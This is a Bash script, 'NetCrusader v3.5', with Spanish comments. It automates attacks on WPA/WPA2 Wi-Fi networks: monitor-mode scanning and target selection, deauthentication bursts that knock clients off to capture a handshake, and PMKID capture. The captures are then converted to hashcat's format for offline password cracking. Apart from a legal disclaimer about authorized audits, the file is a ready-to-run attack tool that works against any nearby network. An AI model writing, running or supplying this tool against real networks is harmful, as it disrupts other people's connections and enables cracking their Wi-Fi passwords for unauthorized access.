#!/bin/bash

# ==========================================================================
# === NetCrusader v3.5 - Lanzador Gráfico Revisado                       ===
# ==========================================================================
# === AVISO LEGAL:                                                       ===
# === Esta herramienta está diseñada con fines educativos y para la      ===
# === auditoría de seguridad de redes de TU PROPIEDAD o con              ===
# === PERMISO EXPLÍCITO del propietario. El uso no autorizado en redes   ===
# === ajenas es ILEGAL. El autor no se responsabiliza del mal uso.       ===
# ==========================================================================

# Verificar si se ejecuta como root
if [ "$EUID" -ne 0 ]; then
  echo -e "\033[0;31mError: Ejecuta este script como root: sudo $0\033[0m"
  exit 1
fi

# Colores
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; BLUE='\033[0;34m'; CYAN='\033[0;36m'; NC='\033[0m'

# Crear directorio temporal para archivos
TMP_DIR=$(mktemp -d)
if [ $? -ne 0 ]; then
  echo -e "${RED}Error al crear directorio temporal.${NC}"
  exit 1
fi

# Función de limpieza que se ejecuta al salir o al presionar Ctrl+C
cleanup() {
  echo -e "\n${GREEN}Iniciando limpieza final...${NC}"
  if [[ -n "$MONITOR_INTERFACE" && -d "/sys/class/net/$MONITOR_INTERFACE" ]]; then
    airmon-ng stop "$MONITOR_INTERFACE" >/dev/null 2>&1
    echo -e "${GREEN}Modo monitor en ${MONITOR_INTERFACE} detenido.${NC}"
  fi
  if [[ -n "$INTERFACE" ]]; then
    echo "Devolviendo control de ${INTERFACE} a NetworkManager..."
    nmcli device set "${INTERFACE}" managed yes >/dev/null 2>&1
  fi
  if [[ -n "$SUDO_USER" ]]; then
    sudo -u "$SUDO_USER" xhost -si:localuser:root >/dev/null 2>&1
  fi
  if [[ -d "$TMP_DIR" ]]; then
    rm -rf "$TMP_DIR"
    echo -e "${GREEN}Archivos temporales eliminados.${NC}"
  fi
  echo -e "${GREEN}Limpieza completada.${NC}"
  stty sane
  exit 0
}
trap 'echo -e "\n\n${RED}🛑 Interrupción detectada.${NC}"; cleanup' SIGINT SIGTERM

# Verificar que todas las dependencias necesarias están instaladas
check_dependencies() {
  for cmd in airmon-ng airodump-ng aireplay-ng aircrack-ng iwconfig nmcli hcxpcapngtool hcxdumptool mdk4 realpath xterm awk grep sed; do
    if ! command -v "$cmd" &>/dev/null; then
      echo -e "${RED}Dependencia faltante: $cmd. Instálala para continuar.${NC}"
      exit 1
    fi
  done
}

# Selección de interfaz (mejorada para ser más robusta)
select_interface() {
  echo "Detectando interfaces Wi-Fi..."
  declare -a VALID_IFACES=()
  
  while read -r IFACE; do
    DEVICE_PATH=$(realpath "/sys/class/net/$IFACE/device" 2>/dev/null)
    if [[ "$DEVICE_PATH" == *"/usb"* ]]; then
      VALID_IFACES+=("$IFACE")
    elif [[ "$DEVICE_PATH" == *"/pci"* ]]; then
      echo -e " 🛡️  ${YELLOW}Ignorando interfaz interna ${IFACE} para proteger tu conexión.${NC}"
    fi
  done < <(ls /sys/class/net | grep "wlan")

  if [ ${#VALID_IFACES[@]} -eq 0 ]; then echo -e "${RED}No se encontró ninguna interfaz Wi-Fi USB externa.${NC}"; exit 1; fi
  
  echo -e "\n${GREEN}Interfaces disponibles para auditoría:${NC}"
  for i in "${!VALID_IFACES[@]}"; do
    NUM=$((i + 1)); echo -e "${NUM}: ${BLUE}${VALID_IFACES[$i]}${NC}"
  done

  read -p "Selecciona el número de la interfaz a utilizar: " IFACE_NUM
  INDEX=$((IFACE_NUM - 1)); INTERFACE=${VALID_IFACES[$INDEX]}
  if [[ -z "$INTERFACE" ]]; then echo -e "${RED}Selección inválida.${NC}"; exit 1; fi

  echo "Desvinculando ${INTERFACE} de NetworkManager..."; nmcli device set "${INTERFACE}" managed no
  
  echo "Intentando activar modo monitor en ${INTERFACE}..."
  # CORRECCIÓN: Se obtiene el nombre de la interfaz de monitor de forma fiable
  MONITOR_INTERFACE=$(airmon-ng start "${INTERFACE}" | sed -n 's/.* monitor mode vif enabled on \([^ ]*\) .*/\1/p' | head -n 1)
  
  if ! iwconfig "$MONITOR_INTERFACE" 2>/dev/null | grep -q "Mode:Monitor"; then
    echo -e "${RED}Error al activar modo monitor en $INTERFACE.${NC}"; nmcli device set "${INTERFACE}" managed yes; exit 1;
  fi
  echo -e "${GREEN}Modo monitor activado con éxito en ${MONITOR_INTERFACE}.${NC}"
}

# Selección de directorio de salida
select_output_dir() {
  read -p "Ingresa la carpeta para guardar los archivos finales (Enter para './output'): " OUTPUT_DIR
  if [ -z "$OUTPUT_DIR" ]; then OUTPUT_DIR="./output"; fi
  mkdir -p "$OUTPUT_DIR"
  echo -e "${GREEN}Los archivos capturados se guardarán en: $OUTPUT_DIR${NC}"
}

# Escaneo de redes
scan_networks() {
  echo -e "\n${YELLOW}Iniciando escaneo de redes durante 15 segundos...${NC}"
  echo -e "La ventana de xterm mostrará las redes. Cierra la ventana o espera a que termine."
  sleep 2

  if [ -z "$SUDO_USER" ] || [ -z "$DISPLAY" ]; then
    echo -e "${RED}Error: Se requiere una sesión gráfica de usuario. Ejecuta con 'sudo' desde un terminal de usuario.${NC}"
    cleanup
  fi

  sudo -u "$SUDO_USER" xhost +si:localuser:root >/dev/null 2>&1
  AIRODUMP_CMD="airodump-ng --band abg --write $TMP_DIR/scan --output-format csv $MONITOR_INTERFACE"
  
  # CORRECCIÓN: Se elimina pkexec, ya que el script se ejecuta como root
  xterm -T "NetCrusader - Escaneo de Redes" -e "bash -c '$AIRODUMP_CMD; echo \"Presiona Enter para continuar...\"; read'" 2> "$TMP_DIR/airodump_error.log" &
  AIRODUMP_PID=$!

  sleep 15 && kill -SIGINT $AIRODUMP_PID 2>/dev/null &
  WAIT_PID=$!
  wait $AIRODUMP_PID
  kill $WAIT_PID 2>/dev/null

  sleep 1
  if [ ! -s "$TMP_DIR/scan-01.csv" ]; then
    echo -e "${RED}Error: El escaneo no produjo resultados.${NC}"; cat "$TMP_DIR/airodump_error.log"; cleanup;
  fi
  echo -e "${GREEN}Escaneo completado.${NC}"
}

# Selección de red objetivo
select_target() {
  echo -e "\n${GREEN}Redes WPA/WPA2 encontradas:${NC}"
  
  # CORRECCIÓN: Se implementa la tabla con formato perfecto usando printf y awk
  printf "${YELLOW}%-3s %-17s %-23s %-6s %-8s${NC}\n" "Nº" "BSSID" "ESSID" "Canal" "Usuarios"
  printf "${YELLOW}%.s-" {1..60} && echo

  sed -n '/BSSID,/,/Station MAC,/p' "$TMP_DIR/scan-01.csv" | grep ", WPA" > "$TMP_DIR/aps.csv"
  sed -n '/Station MAC/,$p' "$TMP_DIR/scan-01.csv" > "$TMP_DIR/stations.csv"
  
  if [ ! -s "$TMP_DIR/aps.csv" ]; then
    echo -e "${RED}No se encontraron redes WPA/WPA2.${NC}"; cleanup;
  fi

  awk '
  BEGIN { FS=","; RED="\033[0;31m"; GREEN="\033[0;32m"; NC="\033[0m"; i=1; }
  FNR==NR {
      gsub(/^[ \t]+|[ \t]+$/, "", $6);
      if ($6 != "" && $6 != "(not associated)") { stations[$6]++; }
      next;
  }
  {
      gsub(/^[ \t]+|[ \t]+$/, "", $1);
      gsub(/^[ \t]+|[ \t]+$/, "", $4);
      gsub(/^[ \t]+|[ \t]+$/, "", $14);
      bssid = $1;
      essid = ($14 == "" ? "Hidden SSID" : $14);
      channel = $4;
      count = stations[bssid] + 0;
      color = (count == 0 ? RED : GREEN);
      printf "%-3s %s%-17s %-23s %-6s %-8s%s\n", i, color, bssid, essid, channel, count, NC;
      i++;
  }' "$TMP_DIR/stations.csv" "$TMP_DIR/aps.csv"

  read -p "Ingresa el número de la red objetivo: " TARGET_NUM
  if ! [[ "$TARGET_NUM" =~ ^[0-9]+$ ]] || [ "$TARGET_NUM" -lt 1 ] || [ "$TARGET_NUM" -gt "$(wc -l < "$TMP_DIR/aps.csv")" ]; then
    echo -e "${RED}Selección inválida.${NC}"; return 1; # Regresa error para repetir
  fi

  LINE=$(sed -n "${TARGET_NUM}p" "$TMP_DIR/aps.csv")
  BSSID=$(echo "$LINE" | awk -F',' '{print $1}' | sed 's/^[ \t]*//;s/[ \t]*$//')
  ESSID=$(echo "$LINE" | awk -F',' '{print $14}' | sed 's/^[ \t]*//;s/[ \t]*$//')
  CHANNEL=$(echo "$LINE" | awk -F',' '{print $4}' | sed 's/^[ \t]*//;s/[ \t]*$//')
  [ -z "$ESSID" ] && ESSID="Hidden SSID"

  echo -e "${GREEN}Objetivo seleccionado: $ESSID ($BSSID) en canal $CHANNEL${NC}"
  return 0
}

# Captura de PMKID
pmkid_capture() {
  echo -e "\n${YELLOW}Iniciando captura de PMKID...${NC}"
  
  BSSID_NO_COLON=$(echo "$BSSID" | tr -d ':')
  echo "Capturando durante 60 segundos..."
  hcxdumptool -i "$MONITOR_INTERFACE" --filtermac_ap="$BSSID_NO_COLON" --filtermode=2 -o "$TMP_DIR/pmkid.pcapng" --enable_status=1 &
  HCD_PID=$!
  sleep 60
  kill "$HCD_PID" 2>/dev/null
  wait "$HCD_PID" 2>/dev/null

  hcxpcapngtool -o "$TMP_DIR/pmkid.22000" "$TMP_DIR/pmkid.pcapng" >/dev/null 2>&1

  if [ -s "$TMP_DIR/pmkid.22000" ]; then
    echo -e "${GREEN}¡PMKID capturado con éxito!${NC}"; return 0;
  else
    echo -e "${RED}No se pudo capturar PMKID.${NC}"; return 1;
  fi
}

# Captura de handshake
handshake_capture() {
  echo -e "\n${YELLOW}Iniciando captura de handshake...${NC}"
  AIRODUMP_CMD="airodump-ng --bssid $BSSID --channel $CHANNEL --write $TMP_DIR/handshake $MONITOR_INTERFACE"
  xterm -T "NetCrusader - Captura Handshake" -e "bash -c '$AIRODUMP_CMD; read'" &
  AIRODUMP_PID=$!
  
  sleep 5
  echo -e "${RED}Enviando ráfagas de desautenticación...${NC}"
  aireplay-ng --deauth 15 -a "$BSSID" "$MONITOR_INTERFACE" 2>&1 | sed "s/^/${RED}/; s/$/${NC}/"
  
  echo -e "${GREEN}ACCIÓN: Espera a que aparezca [ WPA handshake: ... ] en la ventana de xterm y CIÉRRALA.${NC}"
  wait $AIRODUMP_PID
  
  CAP_FILE=$(ls -t "$TMP_DIR"/handshake-*.cap 2>/dev/null | head -n 1)
  if [ -n "$CAP_FILE" ] && aircrack-ng "$CAP_FILE" 2>&1 | grep -q "1 handshake"; then
    echo -e "${GREEN}¡Handshake capturado con éxito!${NC}"; return 0;
  else
    echo -e "${RED}No se pudo confirmar la captura del handshake.${NC}"; return 1;
  fi
}

# Conversión a formato Hashcat
convert_to_hashcat() {
  local CAP_FILE
  # Busca el archivo de captura más reciente (.cap o .pcapng)
  CAP_FILE=$(ls -t "$TMP_DIR"/*.cap "$TMP_DIR"/*.pcapng 2>/dev/null | head -n 1)
  
  if [ -z "$CAP_FILE" ]; then
    echo -e "${YELLOW}No hay nada que convertir.${NC}"; return;
  fi
  
  read -p "¿Convertir la captura a formato Hashcat (.22000)? (s/n): " CONVERT
  if [[ "$CONVERT" != "s" && "$CONVERT" != "S" ]]; then return; fi
  
  local HASH_FILENAME="${ESSID// /_}_${BSSID//:/}.22000"
  hcxpcapngtool -o "$OUTPUT_DIR/$HASH_FILENAME" "$CAP_FILE" >/dev/null 2>&1
  
  if [ -s "$OUTPUT_DIR/$HASH_FILENAME" ]; then
    echo -e "${GREEN}Conversión completada. Guardado en: ${BLUE}$OUTPUT_DIR/$HASH_FILENAME${NC}"
  else
    echo -e "${RED}Error en la conversión.${NC}"
  fi
}

# --- FLUJO PRINCIPAL ---
echo -e "${CYAN}===================================================${NC}"
echo -e "${GREEN}     NetCrusader v3.5 - Lanzador Gráfico${NC}"
echo -e "${CYAN}===================================================${NC}"
echo -e "${YELLOW}Recuerda usar esta herramienta de forma responsable y ética.${NC}\n"

check_dependencies
select_output_dir
select_interface
scan_networks

# CORRECCIÓN: Flujo principal simplificado y más lógico
while true; do
  select_target || continue # Si la selección de red es inválida, vuelve a empezar

  echo -e "\n${YELLOW}Elige un método de captura para $ESSID:${NC}"
  echo "1. Handshake (Ataque de desautenticación)"
  echo "2. PMKID (Ataque pasivo, más rápido si funciona)"
  read -p "Opción: " METHOD

  success=false
  case "$METHOD" in
    1) handshake_capture && success=true ;;
    2) pmkid_capture && success=true ;;
    *) echo -e "${RED}Opción inválida.${NC}" ;;
  esac

  if $success; then
    convert_to_hashcat
    break # Sale del bucle principal si la captura fue exitosa
  fi
  
  read -p "¿La captura falló. Quieres intentar con otra red? (s/n): " RETRY
  if [[ "$RETRY" != "s" && "$RETRY" != "S" ]]; then
    break # Sale si el usuario no quiere reintentar
  fi
done

read -p "Proceso finalizado. Presiona Enter para salir y limpiar..."
cleanup

